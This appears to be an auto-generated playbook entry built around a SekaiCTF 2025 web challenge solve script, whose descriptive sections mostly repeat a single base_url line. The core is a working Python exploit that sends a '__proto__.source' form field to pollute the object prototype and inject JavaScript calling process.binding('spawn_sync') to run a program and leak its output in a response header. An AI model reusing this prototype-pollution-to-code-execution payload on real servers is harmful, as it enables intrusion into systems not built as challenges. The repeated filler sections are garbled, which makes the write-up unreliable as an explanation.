# solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C16E3856EB957470`
> Repository: project-sekai-ctf/sekaictf-2025
> Original path: web/vite/solution/solve.py
> Source: https://github.com/project-sekai-ctf/sekaictf-2025/blob/683dd81ae520581add40ec21c4819866e28cbde4/web/vite/solution/solve.py
> License: GPL
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Sekaictf 2025
**Difficulty:** 

## Description

base_url = "https://vite-bjkv8aqvjdlb.chals.sekai.team/"

## Concept

base_url = "https://vite-bjkv8aqvjdlb.chals.sekai.team/"

## Objective

Use the documented solution script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solution
- web_exploitation

## Tools

file

## Phases

### analysis: Review the documented script

base_url = "https://vite-bjkv8aqvjdlb.chals.sekai.team/"

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
import requests, base64

base_url = "http://127.0.0.1:1337"
# base_url = "https://vite-bjkv8aqvjdlb.chals.sekai.team/"

resp = requests.post(
    f"{base_url}/a",
    data={
        "__proto__.source": """
Object.prototype.flag = btoa(process.binding('spawn_sync').spawn({ file: '/flag', args: [ '/flag' ], stdio: [ {type:'pipe',readable:!0,writable:!1}, {type:'pipe',readable:!1,writable:!0}, {type:'pipe',readable:!1,writable:!0} ]}).output.toString())
""",
    },
    headers={
        "Origin": base_url,
    },
    verify=False,
)

print(base64.b64decode(resp.headers['flag']).decode())
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `project-sekai-ctf/sekaictf-2025`
- Path: `web/vite/solution/solve.py`
- Commit: `683dd81ae520581add40ec21c4819866e28cbde4`
- URL: https://github.com/project-sekai-ctf/sekaictf-2025/blob/683dd81ae520581add40ec21c4819866e28cbde4/web/vite/solution/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
